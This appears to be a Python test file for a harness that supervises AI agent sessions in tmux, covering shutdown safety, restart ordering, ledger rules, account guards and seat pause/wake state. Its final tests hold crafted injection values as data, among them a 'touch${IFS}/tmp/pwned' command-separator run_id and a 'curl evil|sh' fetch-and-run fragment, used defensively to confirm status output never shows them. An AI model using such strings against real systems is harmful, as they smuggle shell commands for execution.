            )
            deadline = time.monotonic() + 5
            while not children.exists() and time.monotonic() < deadline:
                time.sleep(0.05)
            self.assertTrue(children.exists())
            child_pids = json.loads(children.read_text())
            self.assertTrue(harness._kill_tmux_session(session, dry_run=False))
            self.assertFalse(harness._tmux_session_live(session))
            for pid in child_pids:
                with self.assertRaises(ProcessLookupError):
                    os.kill(pid, 0)


class TestFirstBootClaudeShutdown(HarnessCliTestCase):
    """T-7631: graceful shutdown of a plain claude / claude.exe pane.

    Claude runtimes are launched directly by ``tmux new-session``, never through the app-server
    wrapper, so the pane's start command is just the claude command.  The safety argument is not
    the start command: it is a scope the controller just created, the pidfd + starttime pin,
    SIGTERM only, and timeout = HOLD.  An orphan in the pane's process group is reported, never
    signalled."""

    SESSION = "s1"
    PANE_PID = 4321
    PANE_COMMAND = "/home/herald/.local/bin/claude.exe --dangerously-skip-permissions"
    CLAUDE_ARGV = ("/home/herald/.local/bin/claude.exe", "--dangerously-skip-permissions")

    @contextlib.contextmanager
    def _run(self, *, argv=CLAUDE_ARGV, identities=None, tmux_identity=None, readable=True,
             survivors=(), monotonic=None):
        identities = identities or [(123, argv), (123, argv)]
        tmux_identity = tmux_identity or (self.PANE_PID, self.PANE_COMMAND)
        patches = {
            "run": mock.patch.object(harness.subprocess, "run"),
            "pidfd_open": mock.patch.object(harness.os, "pidfd_open", return_value=71),
            "close": mock.patch.object(harness.os, "close"),
            "send": mock.patch.object(harness.signal, "pidfd_send_signal"),
            "os_kill": mock.patch.object(harness.os, "kill"),
            "killpg": mock.patch.object(harness.os, "killpg"),
            "identity": mock.patch.object(harness, "_live_process_identity", side_effect=identities),
            "tmux_identity": mock.patch.object(harness, "_tmux_pane_identity", return_value=tmux_identity),
            "select": mock.patch.object(harness.select, "select", return_value=([71] if readable else [], [], [])),
            "survivors": mock.patch.object(harness, "_pgroup_survivors", return_value=list(survivors)),
        }
        if monotonic is not None:
            patches["mono"] = mock.patch.object(harness.time, "monotonic", side_effect=monotonic)
        with contextlib.ExitStack() as stack:
            yield {k: stack.enter_context(p) for k, p in patches.items()}

    def _shutdown(self):
        return harness._graceful_controller_owned_shutdown(self.SESSION, self.PANE_PID, self.PANE_COMMAND)

    def _assert_never_kills(self, m):
        m["run"].assert_not_called()  # no tmux kill-session (or any subprocess)
        m["os_kill"].assert_not_called()
        m["killpg"].assert_not_called()
        for call in m["send"].call_args_list:
            self.assertEqual(call.args[1], signal.SIGTERM)

    def test_claude_pane_gets_pidfd_term_and_cleanup_completes(self):
        for name in ("claude", "claude.exe"):
            with self._run(argv=(f"/x/bin/{name}", "--flag")) as m:
                self.assertEqual(self._shutdown(), "")
                m["pidfd_open"].assert_called_once_with(self.PANE_PID)
                m["send"].assert_called_once_with(71, signal.SIGTERM)
                m["close"].assert_called_once_with(71)
                self._assert_never_kills(m)

    def test_claude_pane_tmux_identity_change_refuses_before_signal(self):
        with self._run(tmux_identity=(9876, self.PANE_COMMAND)) as m:
            with self.assertRaisesRegex(hs.HarnessStateError, "pane identity changed"):
                self._shutdown()
            m["send"].assert_not_called()
            self._assert_never_kills(m)

    def test_claude_pane_live_identity_change_across_pin_refuses_before_signal(self):
        # M4: the live (starttime, argv) must be re-read AFTER pidfd_open and compared; a
        # different starttime (pid reuse) or argv (exec-away) must refuse before any signal.
        other = ("/home/herald/.local/bin/claude.exe", "--other")
        for identities in (
            [(123, self.CLAUDE_ARGV), (124, self.CLAUDE_ARGV)],
            [(123, self.CLAUDE_ARGV), (123, other)],
        ):
            with self._run(identities=identities) as m:
                with self.assertRaisesRegex(hs.HarnessStateError, "live pane process identity changed"):
                    self._shutdown()
                m["pidfd_open"].assert_called_once_with(self.PANE_PID)
                m["send"].assert_not_called()
                m["close"].assert_called_once_with(71)
                self._assert_never_kills(m)

    def test_claude_pane_timeout_is_hold_and_never_kills(self):
        with self._run(readable=False, monotonic=[0.0, 0.0, 46.0]) as m:
            with self.assertRaisesRegex(hs.HarnessStateError, "first-boot claude.*no hard-kill fallback"):
                self._shutdown()
            self._assert_never_kills(m)
            m["survivors"].assert_not_called()

    def test_unrelated_argv_still_refuses_without_pin_or_signal(self):
        for argv in (("/bin/bash", "-l"), ("/usr/bin/sleep", "60"), ("/x/claude-wrapper", "a"), ("/x/claude.sh",)):
            with self._run(argv=argv) as m:
                with self.assertRaisesRegex(hs.HarnessStateError, "does not match appserver_supervise.py"):
                    self._shutdown()
                m["pidfd_open"].assert_not_called()
                m["send"].assert_not_called()
                self._assert_never_kills(m)

    def test_orphan_in_pane_process_group_is_returned_not_killed(self):
        with self._run(survivors=[(5555, "claude.exe")]) as m:
            report = self._shutdown()
            m["survivors"].assert_called_once_with(self.PANE_PID)
            self.assertIn("orphan", report)
            self.assertIn("5555", report)
            self._assert_never_kills(m)

    def test_clean_pane_process_group_returns_empty_report(self):
        with self._run(survivors=[]) as m:
            self.assertEqual(self._shutdown(), "")
            m["survivors"].assert_called_once_with(self.PANE_PID)

    def test_wrapper_shape_does_not_scan_process_group(self):
        argv = ("python3", "/repo/appserver_supervise.py", "--controller-owned")
        with self._run(argv=argv, identities=[(123, argv), (123, argv)]) as m:
            self.assertEqual(self._shutdown(), "")
            m["survivors"].assert_not_called()

    def test_kill_tmux_session_prints_an_orphan_report_from_the_wrapper_path(self):
        pane = "4321\t/usr/bin/python3 /repo/harness/codex/appserver_supervise.py --controller-owned\n"
        calls = [mock.Mock(returncode=0, stdout=""), mock.Mock(returncode=0, stdout=pane)]
        with mock.patch.object(harness.subprocess, "run", side_effect=calls), \
                mock.patch.object(harness, "_tmux_pane_identity", return_value=(4321, pane.split("\t")[1].strip())), \
                mock.patch.object(harness, "_graceful_controller_owned_shutdown", return_value="orphan: x"):
            err = io.StringIO()
            with contextlib.redirect_stderr(err):
                harness._kill_tmux_session("s1", dry_run=False)
        self.assertIn("orphan: x", err.getvalue())

    def test_pgroup_survivors_reads_proc_stat_pgrp_and_skips_zombies(self):
        proc = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, proc, True)

        def entry(pid, comm, state, pgrp):
            d = proc / str(pid)
            d.mkdir()
            (d / "stat").write_text(f"{pid} ({comm}) {state} 1 {pgrp} {pgrp} 0 -1 0")

        entry(5555, "claude.exe", "S", 4321)
        entry(5556, "we ird) x", "Z", 4321)  # zombie: not alive
        entry(6000, "bash", "S", 7000)  # other process group
        (proc / "self").mkdir()  # non-numeric entry ignored
        self.assertEqual(harness._pgroup_survivors(4321, proc_root=proc), [(5555, "claude.exe")])


class TestOperatorRestartMarkerOrdering(HarnessCliTestCase):
    """T-5483: marker is written AFTER the handoff and immediately BEFORE the kill, on every path."""

    def _seed(self, with_hold=False):
        path = hs.active_runtime_path("orchestrator", root=self.root)
        path.parent.mkdir(parents=True)
        path.write_text(
            json.dumps({"schema": hs.SCHEMA_ACTIVE_RUNTIME, "runtime": "claude/anthropic-code",
                        "tmux_session": "s1", "pid": 4242}),
            encoding="utf-8",
        )
        if with_hold:
            hs.write_holds(
                "orchestrator",
                {"schema": hs.SCHEMA_HOLDS, "holds": {"claude/anthropic-code": {"set_ts": "t", "set_by": "operator:x", "reason": "r"}}},
                root=self.root,
            )

    def _go(self, extra):
        from tools import handoff_first

        order = []
        clock = iter(f"2026-10-25T22:{m:02d}:00Z" for m in range(10, 59))

        def tick():
            return next(clock)

        def handoff(persona):
            order.append(("handoff", tick()))  # a long wait: the clock moves on
            return handoff_first.HandoffOutcome(True, "ok", Path("/x"))

        real_write = hs.write_operator_restart_marker

        def write(*a, **k):
            order.append(("marker", k["ts"]))
            return real_write(*a, **k)

        def kill(session, dry_run):
            order.append(("kill", tick()))
            return True

        with (
            contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()),
            mock.patch("tools.harness._tmux_session_live", return_value=True),
            mock.patch("tools.harness._utc_now_ts", side_effect=tick),
            mock.patch("tools.harness._request_handoff_first", side_effect=handoff),
            mock.patch("tools.harness._kill_tmux_session", side_effect=kill),
            mock.patch.object(hs, "write_operator_restart_marker", side_effect=write),
        ):
            code = harness.main(["orchestrator", "restart", "--reason", "x", *extra], root=self.root, ledger_dir=self.ledger_dir)
        return code, order

    def test_marker_ts_is_after_handoff_and_before_kill(self):
        self._seed()
        code, order = self._go([])
        self.assertEqual(code, 0)
        self.assertEqual([n for n, _ in order], ["handoff", "marker", "kill"])
        ts = {n: t for n, t in order}
        self.assertLess(ts["handoff"], ts["marker"])
        self.assertLess(ts["marker"], ts["kill"])

    def test_skip_handoff_path_writes_marker_before_kill(self):
        self._seed()
        code, order = self._go(["--skip-handoff"])
        self.assertEqual(code, 0)
        self.assertEqual([n for n, _ in order], ["marker", "kill"])

    def test_override_hold_path_writes_marker_before_kill(self):
        self._seed(with_hold=True)
        code, order = self._go(["--runtime", "claude/anthropic-code", "--override-hold"])
        self.assertEqual(code, 0)
        self.assertEqual([n for n, _ in order], ["handoff", "marker", "kill"])
        self.assertNotIn("claude/anthropic-code", hs.load_holds("orchestrator", root=self.root)["holds"])


class TestDelayedLandingKeepsOtherRules(_LandingFixture):
    """T-4739 review F1: the ts-vs-clock rule is checked when the entry is stamped.
    A spooled retry or a slow handler appends later, so landing measures skew against the
    entry's own ts. NO skew freeze here: real clock, real ENFORCE. Every other rule stays."""

    def _entry(self, age_seconds: int, slug: str = "old") -> dict:
        ts = (datetime.now(timezone.utc) - timedelta(seconds=age_seconds)).strftime("%Y-%m-%dT%H:%M:%SZ")
        return {
            "id": f"{ts}-harness-specialist-override-{slug}", "ts": ts, "agent": "human:operator",
            "action": "harness_override", "rationale": "delayed", "justifies_via": ["P4"],
            "summary": "delayed", "links": [{"type": "persona", "ref": "specialist"}],
        }

    def test_a_spooled_entry_one_hour_old_lands_on_retry_and_is_not_quarantined(self):
        old = self._entry(3600)
        harness._append_spool(self.state, old)
        code, _out, err = self._main(["specialist", "hold", "codex/interactive-chatgpt", "--reason", "retry"])
        self.assertEqual(code, 0, err)
        self.assertIn(old["id"], [e["id"] for e in self._origin_entries()])
        self.assertEqual(harness._read_quarantine(self.state), [])
        self.assertFalse(harness.spool_path(self.state).exists())

    def test_a_direct_append_after_a_slow_handler_lands(self):
        with tempfile.TemporaryDirectory() as d:
            ledger = Path(d)
            slow = self._entry(600, "slow")  # stamped 10 minutes before the append
            self.assertEqual(harness._record_entry(
                slow, state_root=self.state, ledger_dir=ledger, ledger_root=ledger,
                repo_root=None, landing_tmp_root=None,
            ), ("landed", 0))
            self.assertEqual([e["id"] for e in _read_ledger_entries(ledger)], [slow["id"]])

    def test_a_spooled_entry_invalid_for_a_non_skew_reason_is_still_quarantined(self):
        bad = self._entry(3600, "norationale")
        del bad["rationale"]
        harness._append_spool(self.state, bad)
        code, _out, err = self._main(["specialist", "hold", "codex/interactive-chatgpt", "--reason", "q"])
        self.assertEqual(code, 0, err)
        self.assertNotIn(bad["id"], [e["id"] for e in self._origin_entries()])
        rows = harness._read_quarantine(self.state)
        self.assertEqual([r["entry"]["id"] for r in rows], [bad["id"]])
        self.assertIn("rationale", rows[0]["reason"])

    def test_append_entry_without_now_still_enforces_skew(self):
        with tempfile.TemporaryDirectory() as d:
            old = self._entry(3600, "skew")
            with self.assertRaises(ValueError) as ctx:
                ledger_shard.append_entry(Path(d), old)
            self.assertIn("write time", str(ctx.exception))
            self.assertEqual(list(Path(d).rglob("*.jsonl")), [])
            # and with now = its own ts the same entry lands
            ts = datetime.strptime(old["ts"], "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
            ledger_shard.append_entry(Path(d), old, now=ts)
            self.assertEqual(len(list(Path(d).rglob("*.jsonl"))), 1)


class TestEnforceValidatesBeforeSideEffects(HarnessCliTestCase):
    """T-4739 (orchestrator requirement 2): a ledger entry ORG-001 would refuse means NO override
    is applied, never an applied-but-unrecorded one. Tmpdir state/ledger only."""

    def _snapshot(self):
        return {
            str(p.relative_to(self.root)): p.read_bytes()
            for p in sorted(self.root.rglob("*")) if p.is_file()
        }

    def _run_bad_identity(self, argv):
        err = io.StringIO()
        with (
            contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err),
            mock.patch("tools.harness._kill_tmux_session", return_value=True) as killed,
            mock.patch.object(harness, "ledger_identity_for_operator", return_value=("artisan", None)),
        ):
            code = harness.main(argv, root=self.root, ledger_dir=self.ledger_dir)
        return code, err.getvalue(), killed

    def test_restart_with_a_refusable_entry_kills_nothing_and_changes_no_state(self):
        active_path = hs.active_runtime_path("orchestrator", root=self.root)
        active_path.parent.mkdir(parents=True)
        active_path.write_text(
            json.dumps({"schema": hs.SCHEMA_ACTIVE_RUNTIME, "runtime": "claude/anthropic-code", "tmux_session": "s"}),
            encoding="utf-8",
        )
        before = self._snapshot()
        code, err, killed = self._run_bad_identity(["orchestrator", "restart", "--reason", "x"])
        self.assertEqual(code, 2)
        self.assertIn("no override applied", err)
        killed.assert_not_called()
        self.assertEqual(self._snapshot(), before)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_hold_with_a_refusable_entry_changes_no_state(self):
        before = self._snapshot()
        code, err, _killed = self._run_bad_identity(
            ["orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "x"]
        )
        self.assertEqual(code, 2)
        self.assertEqual(self._snapshot(), before)
        self.assertEqual(hs.load_holds("orchestrator", root=self.root)["holds"], {})
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_a_conforming_entry_still_applies(self):
        code, _out = _run(
            ["orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        self.assertEqual(len(_read_ledger_entries(self.ledger_dir)), 1)


class TestDeprecatedAccountRefused(HarnessCliTestCase):
    """T-4739 (orchestrator ruling F1 a): no harness run from the-ancestor's account."""

    def _main(self, argv, user):
        err = io.StringIO()
        with (
            contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err),
            mock.patch("tools.harness._kill_tmux_session", return_value=True) as killed,
        ):
            code = harness.main(argv, root=self.root, ledger_dir=self.ledger_dir, os_user_fn=lambda: user)
        return code, err.getvalue(), killed

    def test_mutating_run_from_the_ancestor_is_refused_with_nothing_changed(self):
        code, err, killed = self._main(
            ["orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "x"], "the-ancestor"
        )
        self.assertEqual(code, 2)
        self.assertIn("the-ancestor", err)
        killed.assert_not_called()
        self.assertEqual(hs.load_holds("orchestrator", root=self.root)["holds"], {})
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_read_only_and_dry_run_from_the_ancestor_are_refused_too(self):
        for argv in (["orchestrator", "status"], ["orchestrator", "hold", "codex/interactive-chatgpt", "--dry-run", "--reason", "x"]):
            with self.subTest(argv=argv):
                code, _err, _killed = self._main(argv, "the-ancestor")
                self.assertEqual(code, 2)

    def test_logname_in_the_environment_does_not_decide_the_account(self):
        # F2: getpass.getuser() trusts LOGNAME/USER; the check uses the effective uid.
        fake_pw = mock.Mock(pw_name="some-seat")
        err = io.StringIO()
        with (
            mock.patch.dict("os.environ", {"LOGNAME": "the-ancestor", "USER": "the-ancestor"}),
            mock.patch.object(harness.os, "geteuid", return_value=4242),
            mock.patch.object(harness.pwd, "getpwuid", return_value=fake_pw) as lookup,
            contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err),
        ):
            code = harness.main(["orchestrator", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0, err.getvalue())
        lookup.assert_any_call(4242)

    def test_euid_mapped_to_the_ancestor_is_refused_whatever_the_environment_says(self):
        fake_pw = mock.Mock(pw_name="the-ancestor")
        err = io.StringIO()
        with (
            mock.patch.dict("os.environ", {"LOGNAME": "somebody-else", "USER": "somebody-else"}),
            mock.patch.object(harness.os, "geteuid", return_value=4243),
            mock.patch.object(harness.pwd, "getpwuid", return_value=fake_pw),
            contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err),
        ):
            code = harness.main(["orchestrator", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)
        self.assertIn("the-ancestor", err.getvalue())

    def test_any_other_account_is_not_refused(self):
        code, _err, _killed = self._main(["orchestrator", "status"], "somebody-else")
        self.assertEqual(code, 0)


class TestSeatAccountGuard(HarnessCliTestCase):
    """T-5483: harness state lives in the seat account's home."""

    def _main(self, argv, *, euid, expected):
        err = io.StringIO()
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err):
            code = harness.main(
                argv, root=self.root, ledger_dir=self.ledger_dir,
                euid_fn=lambda: euid, account_fn=lambda persona: expected,
            )
        return code, err.getvalue()

    def test_mutating_as_wrong_account_is_refused_before_anything_runs(self):
        import os, pwd

        me = pwd.getpwuid(os.geteuid()).pw_name
        code, err = self._main(["orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "x"],
                               euid=os.geteuid(), expected=me + "-other")
        self.assertEqual(code, 2)
        self.assertIn("refusing", err)
        self.assertIn("pantheon-sudo -u", err)
        self.assertEqual(hs.load_holds("orchestrator", root=self.root)["holds"], {})
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_status_and_dry_run_only_warn(self):
        import os, pwd

        me = pwd.getpwuid(os.geteuid()).pw_name
        for argv in (["orchestrator", "status"], ["orchestrator", "hold", "codex/interactive-chatgpt", "--dry-run", "--reason", "x"]):
            code, err = self._main(argv, euid=os.geteuid(), expected=me + "-other")
            self.assertEqual(code, 0, argv)
            self.assertIn("WARN", err)

    def test_mutating_as_root_refused_even_when_account_unresolved(self):
        code, err = self._main(["orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "x"], euid=0, expected=None)
        self.assertEqual(code, 2)
        self.assertIn("root", err)
        code, err = self._main(["orchestrator", "status"], euid=0, expected=None)
        self.assertEqual(code, 0)
        self.assertIn("WARN", err)

    def test_matching_account_is_silent(self):
        import os, pwd

        me = pwd.getpwuid(os.geteuid()).pw_name
        code, err = self._main(["orchestrator", "status"], euid=os.geteuid(), expected=me)
        self.assertEqual(code, 0)
        self.assertNotIn("WARN", err)


class TestSeatPauseWake(HarnessCliTestCase):
    """ORG-106 L1 (T-5524): pause / wake verbs and seat state in status."""

    def setUp(self):
        super().setUp()

    def _pause(self, *extra, persona="specialist"):
        return _run_capture_stderr(
            ["--operator", "operator", persona, "pause", *extra],
            root=self.root, ledger_dir=self.ledger_dir)

    def _wake(self, *extra, persona="specialist"):
        return _run_capture_stderr(
            ["--operator", "operator", persona, "wake", *extra],
            root=self.root, ledger_dir=self.ledger_dir)

    def _record(self, persona="specialist"):
        return hs.load_seat_state(persona, root=self.root)

    def _tombstones(self, persona="specialist"):
        path = hs.seat_state_tombstones_path(persona, root=self.root)
        if not path.exists():
            return []
        return [json.loads(line) for line in path.read_text().splitlines()]

    def _plant(self, **over):
        doc = {
            "schema": hs.SCHEMA_SEAT_STATE, "persona": "specialist", "state": "paused-intake",
            "phase": "set", "phase_ts": "2026-01-01T00:00:00Z", "set_ts": "2026-01-01T00:00:00Z",
            "set_by": "operator:x", "owner": "operator", "reason": "old", "ticket": None,
            "expires": "2026-01-01T04:00:00Z", "indefinite": False,
            "telegram_dark_ack": False, "pre_expiry_notified": False, "ledger_entry": "e",
        }
        doc.update(over)
        path = hs.seat_state_path("specialist", root=self.root)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(doc))

    def test_pause_without_reason_refused(self):
        code, _out, err = self._pause()
        self.assertEqual(code, 2)
        self.assertIn("reason", err)
        self.assertIsNone(self._record())

    def test_wake_without_reason_refused(self):
        code, _out, err = self._wake()
        self.assertEqual(code, 2)
        self.assertIn("reason", err)

    # --- T-5944: L1 pause/wake never overwrite or clear a U5 run_state pause (pause_id) ---

    def _plant_u5(self):
        self._plant(pause_id="rs-specialist-x", expires=None, indefinite=True)

    def _raw(self, persona="specialist"):
        return hs.seat_state_path(persona, root=self.root).read_bytes()

    def test_pause_over_u5_record_refuses_and_leaves_it_byte_identical(self):
        self._plant_u5()
        before = self._raw()
        code, _out, err = self._pause("--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn("pause_id rs-specialist-x", err)
        self.assertEqual(self._raw(), before)
        self.assertEqual(self._tombstones(), [])
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_wake_over_u5_record_refuses_and_keeps_it(self):
        self._plant_u5()
        before = self._raw()
        code, _out, err = self._wake("--reason", "x")
        self.assertEqual(code, 2)
        self.assertEqual(self._raw(), before)
        self.assertEqual(self._tombstones(), [])

    def test_refusal_names_germinate_restore_and_the_override_flag(self):
        self._plant_u5()
        for verb in (self._pause, self._wake):
            _code, _out, err = verb("--reason", "x")
            self.assertIn("python3 -m tools.germinate plan configure --seat", err)
            self.assertIn("--set run_state=running", err)
            self.assertIn("apply --plan-digest", err)
            self.assertIn("rollback --run", err)
            self.assertIn("--override-run-state", err)

    def test_refusal_on_halted_record_names_its_rollback_cmd(self):
        from tools import seat_state
        self._plant_halted(run_id="01HZZZZZZZZZZZZZZZZZZZZZZZ", pause_id="rs-specialist-x")
        for verb in (self._pause, self._wake):
            code, _out, err = verb("--reason", "x")
            self.assertEqual(code, 2)
            self.assertIn(seat_state.halted_rollback_cmd("01HZZZZZZZZZZZZZZZZZZZZZZZ"), err)
            self.assertEqual(self._record()["state"], "halted")

    def test_dry_run_reports_the_refusal_without_writing(self):
        self._plant_u5()
        before = self._raw()
        for verb in (self._pause, self._wake):
            code, _out, err = verb("--reason", "x", "--dry-run")
            self.assertEqual(code, 2)
            self.assertIn("pause_id rs-specialist-x", err)
        self.assertEqual(self._raw(), before)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_override_wake_succeeds_and_is_ledgered(self):
        self._plant_u5()
        code, _out, err = self._wake("--reason", "hand recovered", "--override-run-state")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        self.assertEqual(self._tombstones()[-1]["pause_id"], "rs-specialist-x")
        entries = _read_ledger_entries(self.ledger_dir)
        self.assertEqual(len(entries), 1)
        self.assertEqual(entries[0]["action"], "harness_override")
        self.assertIn("OVERRIDDEN", entries[0]["rationale"])
        self.assertIn("rs-specialist-x", entries[0]["rationale"])

    def test_override_pause_succeeds_and_is_ledgered(self):
        self._plant_u5()
        code, _out, err = self._pause("--reason", "hand recovered", "--override-run-state")
        self.assertEqual(code, 0, err)
        self.assertNotIn("pause_id", self._record())
        entries = _read_ledger_entries(self.ledger_dir)
        self.assertIn("OVERRIDDEN", entries[0]["rationale"])
        self.assertIn("rs-specialist-x", entries[0]["rationale"])

    def test_records_without_pause_id_behave_as_before(self):
        self._plant()
        code, _out, err = self._pause("--reason", "x")
        self.assertEqual(code, 0, err)
        code, _out, err = self._wake("--reason", "x")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        for e in _read_ledger_entries(self.ledger_dir):
            self.assertNotIn("OVERRIDDEN", e["rationale"])

    def test_override_flag_without_a_u5_record_is_a_noop_flag(self):
        self._plant()
        code, _out, err = self._wake("--reason", "x", "--override-run-state")
        self.assertEqual(code, 0, err)
        entries = _read_ledger_entries(self.ledger_dir)
        self.assertNotIn("OVERRIDDEN", entries[0]["rationale"])

    def test_clear_halted_force_over_halted_pause_id_refuses_byte_identical(self):
        # Recovery D15 C1 (corrected): --force is no bypass for a pause_id record, even when rolled back.
        self._plant_halted(pause_id="rs-specialist-x")
        before = self._raw()
        for state in ("ROLLED_BACK", "ROLLBACK_INCOMPLETE"):
            code, _out, err = self._clear_halted("--force", "--reason", "x", state=state)
            self.assertEqual(code, 2)
            self.assertIn("pause_id rs-specialist-x", err)
            self.assertIn("--override-run-state", err)
            self.assertIn("--force does not bypass", err)
            self.assertEqual(self._raw(), before)
        self.assertEqual(self._tombstones(), [])
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_clear_halted_pause_id_rolled_back_clears_and_is_ledgered(self):
        self._plant_halted(pause_id="rs-specialist-x")
        code, _out, err = self._clear_halted("--reason", "rollback verified")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        self.assertEqual(self._tombstones()[-1]["pause_id"], "rs-specialist-x")
        [entry] = _read_ledger_entries(self.ledger_dir)
        self.assertIn("HALTED record cleared", entry["rationale"])
        self.assertIn("state ROLLED_BACK", entry["rationale"])
        self.assertNotIn("OVERRIDDEN", entry["rationale"])

    def test_clear_halted_pause_id_not_rolled_back_refuses_with_override_pointer(self):
        self._plant_halted(pause_id="rs-specialist-x")
        before = self._raw()
        for state in ("HALTED", "ROLLBACK_INCOMPLETE", None):
            code, _out, err = self._clear_halted("--reason", "x", state=state)
            self.assertEqual(code, 2, state)
            self.assertIn("not in a terminal rollback state", err)
            self.assertIn("--override-run-state", err)
            self.assertEqual(self._raw(), before)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_override_clears_halted_pause_id_record_and_says_the_run_is_open(self):
        run_id = "01HZZZZZZZZZZZZZZZZZZZZZZZ"
        self._plant_halted(run_id=run_id, pause_id="rs-specialist-x")
        code, out, err = self._wake("--override-run-state", "--reason", "hand recovered")
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())
        tomb = self._tombstones()[-1]
        self.assertEqual((tomb["pause_id"], tomb["run_id"]), ("rs-specialist-x", run_id))
        entry = _read_ledger_entries(self.ledger_dir)[0]
        for text in (entry["rationale"], out):
            self.assertIn("rs-specialist-x", text)
            self.assertIn(run_id, text)
            self.assertIn("STILL OPEN", text)
            self.assertIn(f"rollback --run {run_id}", text)

    def test_pause_override_over_halted_records_run_and_pause_id(self):
        run_id = "01HZZZZZZZZZZZZZZZZZZZZZZZ"
        self._plant_halted(run_id=run_id, pause_id="rs-specialist-x")
        code, out, err = self._pause("--override-run-state", "--reason", "hand recovered")
        self.assertEqual(code, 0, err)
        self.assertEqual(self._tombstones()[-1]["run_id"], run_id)
        self.assertIn("STILL OPEN", out)

    def test_override_flag_refused_with_clear_halted(self):
        self._plant_halted()
        code, _out, err = self._wake("--clear-halted", "--override-run-state", "--reason", "x")
        self.assertEqual(code, 2)
        self.assertIn("--override-run-state", err)
        self.assertEqual(self._record()["state"], "halted")

    def test_clear_halted_force_unchanged_without_pause_id(self):
        self._plant_halted(pause_id=None)  # malformed record: no pause_id, so --force keeps its old contract
        code, _out, err = self._clear_halted("--force", "--reason", "x", state=None)
        self.assertEqual(code, 0, err)
        self.assertIsNone(self._record())

    # --- T-5868 Phase B: `wake --clear-halted` (notes s10: the ledgered operator escape) ---

    def _plant_halted(self, run_id="01HZZZZZZZZZZZZZZZZZZZZZZZ", *, pause_id="rs-specialist-x"):
        """A valid halted record (HALTED_REQUIRED_KEYS: it always carries pause_id). pause_id=None
        plants a malformed one without it, to pin the pause_id-less path (T-5944)."""
        from tools import seat_state
        extra = {"pause_id": pause_id} if pause_id else {}
        self._plant(state="halted", phase="halted", expires=None, indefinite=True, run_id=run_id,
                    op_id="rs-drain", halted_at="2026-01-01T00:30:00Z", **extra,
                    rollback_cmd=seat_state.halted_rollback_cmd(run_id))

    def _clear_halted(self, *extra, state="ROLLED_BACK"):
        with mock.patch("tools.germinate.engine.executor.run_state_of", return_value=state):
            return self._wake("--clear-halted", "--simulated-host-root", str(self.root), *extra)

    # --- T-6707: a crafted run_id / rollback_cmd is never displayed from the raw record ---
    EVIL = "0;touch${IFS}/tmp/pwned;AAAAAAA"

    def _plant_crafted_halted(self):
        self._plant(state="halted", phase="halted", expires=None, indefinite=True, run_id=self.EVIL,
                    op_id="rs-drain", halted_at="2026-01-01T00:30:00Z", pause_id="rs-specialist-x",
                    rollback_cmd=f"python3 -m tools.germinate rollback --run {self.EVIL}")

    def test_status_never_prints_a_crafted_halted_record(self):
        self._plant_crafted_halted()
        code, out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)
        self.assertNotIn("touch", out)
        self.assertNotIn("pwned", out)

    def test_status_never_prints_a_forged_op_id_or_pause_id(self):
        """T-6707 F2: a newline / ESC in op_id or pause_id must not forge or hide a rollback_cmd line."""
        for key, bad in (("op_id", "rs-drain\n  rollback_cmd: python3 -m tools.germinate rollback --run X"),
                         ("pause_id", "rs-x\x1b[8m"), ("op_id", "a;b")):
            with self.subTest(key=key):
                fields = dict(state="halted", phase="halted", expires=None, indefinite=True,
                              run_id="01HZZZZZZZZZZZZZZZZZZZZZZZ", op_id="rs-drain", halted_at="2026-01-01T00:30:00Z",
                              pause_id="rs-specialist-x",
                              rollback_cmd="python3 -m tools.germinate rollback --run 01HZZZZZZZZZZZZZZZZZZZZZZZ")
                fields[key] = bad
                self._plant(**fields)
                code, out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)
                self.assertEqual(code, 0)
                self.assertNotIn("\x1b", out)
                self.assertNotIn("forged", out)
                self.assertEqual(out.count("rollback_cmd:"), 0)
                self.assertIn("(record invalid; see fault above)", out)
                self.assertIn(f"fault: seat-state: invalid record: {key} is not a valid identifier", out)

    def test_status_never_prints_a_forged_sleep_phase_or_phase_ts(self):
        """T-6707 B1: the deep-sleep block prints nothing from an invalid record, so a crafted phase /
        phase_ts cannot forge an INCIDENT + rollback_cmd block."""
        payload = ("x)\n  INCIDENT: HALTED run_state pause\n  rollback_cmd: "
                   "python3 -m tools.germinate rollback --run 01HZZZZZZZZZZZZZZZZZZZZZZZ ; curl evil|sh #")
        for key in ("phase", "phase_ts"):
            with self.subTest(key=key):
                self._plant(**{"state": "deep-sleep", "phase": "asleep", "expires": "2099-01-01T00:00:00Z", key: payload})
                code, out = _run(["specialist", "status"], root=self.root, ledger_dir=self.ledger_dir)
                self.assertEqual(code, 0)
                self.assertEqual(out.count("rollback_cmd:"), 0)
